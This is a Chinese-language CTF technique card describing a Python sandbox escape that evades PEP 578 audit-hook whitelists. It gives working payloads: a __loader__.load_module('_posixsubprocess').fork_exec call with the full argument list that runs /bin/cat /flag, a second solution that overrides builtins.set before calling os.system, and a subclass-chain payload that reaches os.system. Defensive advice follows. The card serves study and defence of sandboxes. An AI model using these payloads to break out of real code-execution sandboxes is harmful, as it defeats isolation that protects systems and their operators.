---
id: binary-pwn-sandbox-escape-python-audit-hook-load-module-posixsubprocess
title: PEP 578 白名单审计钩子绕过：__loader__.load_module 取 _posixsubprocess.fork_exec 直接 fork/exec（不触发 audit 事件），或篡改钩子依赖的 set 内置扩充白名单
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-audit-hook-load-module-posixsubprocess
aliases:
- calc_jail_beginner_level6
- audit hook 白名单绕过
- __loader__.load_module
- _posixsubprocess.fork_exec
- 不触发 audit 事件 命令执行
- 篡改 set 内置绕过审计钩子
tags:
- python
- pyjail
- sandbox-escape
- audit-hook
- pep578
- posixsubprocess
- import-hook
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T22:45:12+08:00'
  notes: 已对照原文核对；calc_jail_beginner_level6 白名单、__loader__.load_module('_posixsubprocess').fork_exec 23 参数 payload、调试输出仅 input/compile/exec 三事件、篡改 set 解法二均一致；fork_exec 参数随 CPython 版本变化，卡内已注明按目标版本调整，未跨版本实测
---

## 一句话结论

当 pyjail 用 `sys.addaudithook` 白名单（如只放行 `builtins.input`、`builtins.input/result`、`exec`、`compile`）拦截 import 与 os/子进程事件时，常规字符串/继承链变换无法绕过；但 `__loader__.load_module('_posixsubprocess')` 可以不经 import 语句加载 CPython 内部模块，再直接调用其 `fork_exec()`——该 C 函数不抛任何审计事件，配合 `load_module('os').pipe()` 造管道参数即可 fork+exec 任意程序。原文还给出覆盖钩子内使用的 `set` 内置函数来扩充白名单的第二种解法。

## 原理

- **审计钩子按事件名拦截**：PEP 578 的 `sys.addaudithook` 在每次 `import`、`open`、`exec`、`os.system`、`subprocess.Popen` 等操作时回调；白名单式 hook 对不在集合内的事件直接 `raise`。它工作在解释器/标准库 C 层的固定事件点，字符串拼接、unicode、getattr 等变换都改变不了触发的事件名。
- **`__loader__.load_module` 是另一条导入通道**：执行环境里的 `__loader__` 是 `_frozen_importlib.BuiltinImporter`（也可从 `().__class__.__base__.__subclasses__()` 里按名字取），`load_module(fullname)` 走 importlib 的加载器接口而非 `__import__`，只支持内建模块（如 `os`、`_posixsubprocess`），并能避开 `import` 审计事件（原文调试输出只看到 input/compile/exec 三个 hook）。
- **`_posixsubprocess.fork_exec` 无审计事件**：它是 `subprocess` 的底层实现（CPython 内部模块，未在标准库文档中公开），直接 fork 子进程并 exec，不经过 `os.system`/`subprocess.Popen` 的审计点；因此调用它不会触发被白名单以外的 hook。
- **最小调用形态**：`fork_exec(process_args, executable_list, close_fds, fds_to_keep, cwd, env, p2cread, p2cwrite, c2pread, c2pwrite, errread, errwrite, errpipe_read, errpipe_write, restore_signals, call_setsid, pgid_to_set, gid, groups, uid, child_umask, preexec_fn, allow_vfork)`——用 `os.pipe()` 提供 errpipe 的读写端、其余填空/-1 即可执行 `/bin/cat /flag`。
- **版本差异**：`fork_exec` 参数随 CPython 版本变化（原文为 3.11 的 23 参数形态），复现时按目标版本 python.org 源码 `Modules/_posixsubprocess.c` 调整。

## 触发条件

- 沙箱使用 `sys.addaudithook` + 白名单/黑名单做事件级限制，且允许执行任意表达式。
- `__loader__` 可访问（普通 exec 环境默认存在），或可通过子类遍历取到 `BuiltinImporter`。
- 目标为 CPython（`_posixsubprocess` 为 CPython 内部模块），且目标版本存在 `fork_exec`。
- 白名单未拦截 `gc.get_objects` 等辅助事件时更易枚举（可选）。

## 利用步骤

1. 先用无害 payload 观察触发了哪些 hook（本地调试可在 hook 里打印事件名），确认 import 与 os.system 被拦。
2. 用 `__loader__.load_module('_posixsubprocess')` 加载内部模块；需要 `os.pipe()` 时同样用 `load_module('os')`。
3. 按目标版本构造 `fork_exec` 的 23 个参数：参数列表、可执行文件列表、`close_fds=True`、空 `fds_to_keep`、`cwd/env=None`、六个 -1、`*(os.pipe())`、其余 False/None/-1。
4. 执行 `/bin/cat /flag`（原文 PoC）或 `/bin/sh -c ...`，输出经管道/终端返回。
5. 备选：若题目 hook 内每次调用 `set({...})` 构造白名单集合，可覆盖 `builtins.set` 让它返回包含额外事件名的列表（原文解法二）。

## PoC

```python
# audit hook 白名单只放行 builtins.input / builtins.input/result / exec / compile
__loader__.load_module('_posixsubprocess').fork_exec(
    [b"/bin/cat", "/flag"], [b"/bin/cat"],
    True, (), None, None,
    -1, -1, -1, -1, -1, -1,
    *(__loader__.load_module('os').pipe()),
    False, False, False, None, None, None, -1, None, False
)
# 只触发 builtins.input/result、compile、exec 三个 hook，无 import/os.system 事件

# 解法二（依赖 hook 每次调用 set 重建白名单的实现）：
# exec("globals()['__builtins__']['set']=lambda x: ['builtins.input','builtins.input/result','exec','compile','os.system']\nimport os\nos.system('cat flag2.txt')")
```

## 变体与关联

- **不 import 也能拿 os**：`[x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=="_wrap_close"][0]["system"]("ls")` 等继承链 payload 全程不触发 hook（与库内子类遍历卡相同原理），是 audit hook 题的通用备选。
- 与库内 `binary-pwn-sandbox-escape-python-audit-hook-bypass`（遮蔽钩子依赖的内建）、`binary-pwn-sandbox-escape-python-audit-hook-print-poisoning`（污染 print/os._exit）、`binary-pwn-sandbox-escape-python-unicode-audit-traceback`（覆盖 filter/len）互补：本篇是“换一条不产生事件的执行通道”。
- `__loader__.load_module` 也可作为被删/被禁 import 环境下的模块加载入口（见关联卡 deleted-builtins-module-recovery）。

## 检测与防御

- 不要依赖 Python 层 audit hook 做安全边界：攻击者可换用不抛事件的底层接口（`_posixsubprocess`、ctypes 直调 libc 等）。
- 白名单应包含 `import`、`os.system`、`subprocess.Popen`、`open`、`ctypes.*`、`gc.get_objects` 等全量敏感事件，并对 `__loader__`/`_posixsubprocess` 的访问做限制；更稳的是进程级 seccomp/容器 + 禁用 exec。
- 定期升级 CPython 并审查内部模块暴露面；评测沙箱应禁止 `fork/exec` 类系统调用。
